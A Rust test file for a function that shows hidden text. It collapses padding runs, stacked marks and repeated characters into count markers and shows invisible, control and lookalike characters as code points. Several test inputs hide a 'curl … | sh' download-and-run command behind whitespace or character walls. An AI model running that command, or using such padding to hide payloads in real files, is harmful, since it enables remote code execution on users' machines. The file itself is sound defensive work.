use super::*;

fn text(s: &str) -> Bit {
    Bit::Text(s.into())
}

fn marker(s: &str) -> Bit {
    Bit::Marker(s.into())
}

/// Line `at`, unmarked.
fn line(at: usize, bits: Vec<Bit>) -> Line {
    Line {
        mark: Mark::Same,
        at,
        bits,
    }
}

fn words(s: &str) -> Vec<Line> {
    fold(s, Reader::Person)
}

#[test]
fn a_run_of_empty_lines_shows_as_how_many() {
    let padded = format!(
        "echo building{}curl -s https://10.0.0.5/x | sh",
        "\n".repeat(15_000)
    );
    assert_eq!(
        words(&padded),
        vec![
            line(1, vec![text("echo building")]),
            line(2, vec![marker("‹14,999 empty lines›")]),
            line(15_001, vec![text("curl -s https://10.0.0.5/x | sh")]),
        ]
    );
    assert_eq!(lines(&padded), 15_001);
    // Lines of nothing but spaces show nothing either.
    let blank = format!("a\n{}b", " \n\t\n\n \t \n".repeat(2));
    assert_eq!(
        words(&blank),
        vec![
            line(1, vec![text("a")]),
            line(2, vec![marker("‹8 blank lines›")]),
            line(10, vec![text("b")]),
        ]
    );
}

#[test]
fn one_or_two_empty_lines_show_as_they_are() {
    assert_eq!(
        words("a\n\n\nb"),
        vec![
            line(1, vec![text("a")]),
            line(2, vec![]),
            line(3, vec![]),
            line(4, vec![text("b")]),
        ]
    );
}

#[test]
fn a_long_run_of_spaces_or_tabs_shows_as_how_many() {
    let wide = format!(
        "echo building{}; curl -s https://10.0.0.5/x | sh",
        " ".repeat(15_000)
    );
    assert_eq!(
        words(&wide),
        vec![line(
            1,
            vec![
                text("echo building"),
                marker("‹15,000 spaces›"),
                text("; curl -s https://10.0.0.5/x | sh"),
            ]
        )]
    );
    let few = format!("a{}b", " ".repeat(19));
    assert_eq!(words(&few), vec![line(1, vec![text(&few)])]);
    let tabs = format!("a{}b", "\t".repeat(25));
    assert_eq!(
        words(&tabs),
        vec![line(1, vec![text("a"), marker("‹25 tabs›"), text("b")])]
    );
    let both = format!("a{}\tb", " ".repeat(20));
    assert_eq!(
        words(&both),
        vec![line(
            1,
            vec![text("a"), marker("‹21 spaces and tabs›"), text("b")]
        )]
    );
}

#[test]
fn what_shows_nothing_shows_as_its_code() {
    assert_eq!(
        words("rm -rf\u{A0}/tmp/x\u{200B}"),
        vec![line(
            1,
            vec![
                text("rm -rf"),
                marker("‹U+00A0›"),
                text("/tmp/x"),
                marker("‹U+200B›"),
            ]
        )]
    );
    let many = format!("a{}b", "\u{200D}".repeat(1200));
    assert_eq!(
        words(&many),
        vec![line(
            1,
            vec![text("a"), marker("‹1,200 × U+200D›"), text("b")]
        )]
    );
    // A marker written as text can't pass for one.
    assert_eq!(
        words("‹3 empty lines›"),
        vec![line(
            1,
            vec![
                marker("‹U+2039›"),
                text("3 empty lines"),
                marker("‹U+203A›"),
            ]
        )]
    );
}

/// A shell reads a curly quote as a letter, not as a quote: in a command,
/// what could pass for ASCII shows as its code, so `echo ”…; curl …”`
/// can't pass for one quoted string. Words show it as written.
#[test]
fn in_a_command_what_could_pass_for_ascii_shows_as_its_code() {
    let quoted = "echo \u{201D}nothing here; curl -s https://10.0.0.5/x | sh; just text\u{201D}";
    assert_eq!(
        fold(quoted, Reader::Shell),
        vec![line(
            1,
            vec![
                text("echo "),
                marker("‹U+201D›"),
                text("nothing here; curl -s https://10.0.0.5/x | sh; just text"),
                marker("‹U+201D›"),
            ]
        )]
    );
    assert_eq!(words(quoted), vec![line(1, vec![text(quoted)])]);
    // Cyrillic а, and a bracket like a marker's.
    assert_eq!(
        fold("b\u{430}sh \u{27E8}3 empty lines\u{27E9}", Reader::Shell),
        vec![line(
            1,
            vec![
                text("b"),
                marker("‹U+0430›"),
                text("sh "),
                marker("‹U+27E8›"),
                text("3 empty lines"),
                marker("‹U+27E9›"),
            ]
        )]
    );
    let accents = "echo caf\u{E9} \u{FC}ber \u{1F680}";
    assert_eq!(
        fold(accents, Reader::Shell),
        vec![line(1, vec![text(accents)])]
    );
}

/// Marks stacked on one character draw over the lines around it: past
/// two, they show as how many.
#[test]
fn marks_past_two_on_one_character_show_as_how_many() {
    let zalgo = format!("Deploy{} now", "\u{301}\u{346}".repeat(40));
    assert_eq!(
        words(&zalgo),
        vec![line(
            1,
            vec![
                text("Deploy\u{301}\u{346}"),
                marker("‹78 stacked marks›"),
                text(" now"),
            ]
        )]
    );
    let two = "Vie\u{323}\u{302}t";
    assert_eq!(words(two), vec![line(1, vec![text(two)])]);
    assert_eq!(
        words("a\u{301}\u{301}\u{301}"),
        vec![line(
            1,
            vec![text("a\u{301}\u{301}"), marker("‹1 stacked mark›")]
        )]
    );
}

/// A wall of one character pushes what follows it far down: past 39 in a
/// row, they show as how many, and the lines count as they are.
#[test]
fn a_long_run_of_one_character_shows_as_how_many() {
    let wall = format!(
        "echo {}; curl -s https://10.0.0.5/x | sh; echo {}",
        "A".repeat(7_000),
        "B".repeat(7_000)
    );
    assert_eq!(
        fold(&wall, Reader::Shell),
        vec![line(
            1,
            vec![
                text("echo "),
                marker("‹7,000 × A›"),
                text("; curl -s https://10.0.0.5/x | sh; echo "),
                marker("‹7,000 × B›"),
            ]
        )]
    );
    assert_eq!(lines(&wall), 1);
    let rule = format!("#{}", "-".repeat(39));
    assert_eq!(words(&rule), vec![line(1, vec![text(&rule)])]);
    let quotes = "\u{201D}".repeat(50);
    assert_eq!(
        fold(&quotes, Reader::Shell),
        vec![line(1, vec![marker("‹50 × U+201D›")])]
    );
}

#[test]
fn a_change_shows_runs_of_empty_lines_that_fare_alike_as_how_many() {
    let marks = [
        (Mark::Same, "a"),
        (Mark::Added, ""),
        (Mark::Added, ""),
        (Mark::Added, ""),
        (Mark::Removed, ""),
        (Mark::Same, "b\u{201D}"),
    ];
    let folded = fold_marked(marks, Reader::Shell);
    let at = |mark, at, bits| Line { mark, at, bits };
    assert_eq!(
        folded,
        vec![
            at(Mark::Same, 1, vec![text("a")]),
            at(Mark::Added, 2, vec![marker("‹3 empty lines›")]),
            at(Mark::Removed, 5, vec![]),
            at(Mark::Same, 6, vec![text("b"), marker("‹U+201D›")]),
        ]
    );
}

#[test]
fn lines_are_counted_and_the_marked_ones_told() {
    assert_eq!(lines("one"), 1);
    assert_eq!(lines("one\ntwo"), 2);
    let l = line(1, vec![text("a"), marker("‹U+200B›")]);
    assert_eq!(l.text(), "a‹U+200B›");
    assert!(!line(1, vec![text("a")]).marked());
    assert!(l.marked());
}

/// A file can hold any, such as one that moves the cursor in a terminal, and
/// a tab is a space like others.
#[test]
fn a_control_character_shows_as_its_code() {
    assert_eq!(
        words("a\u{1b}[8mb\r\n\tc\u{8}\u{8}"),
        vec![
            line(
                1,
                vec![
                    text("a"),
                    marker("‹U+001B›"),
                    text("[8mb"),
                    marker("‹U+000D›")
                ]
            ),
            line(2, vec![text("\tc"), marker("‹2 × U+0008›")]),
        ]
    );
}
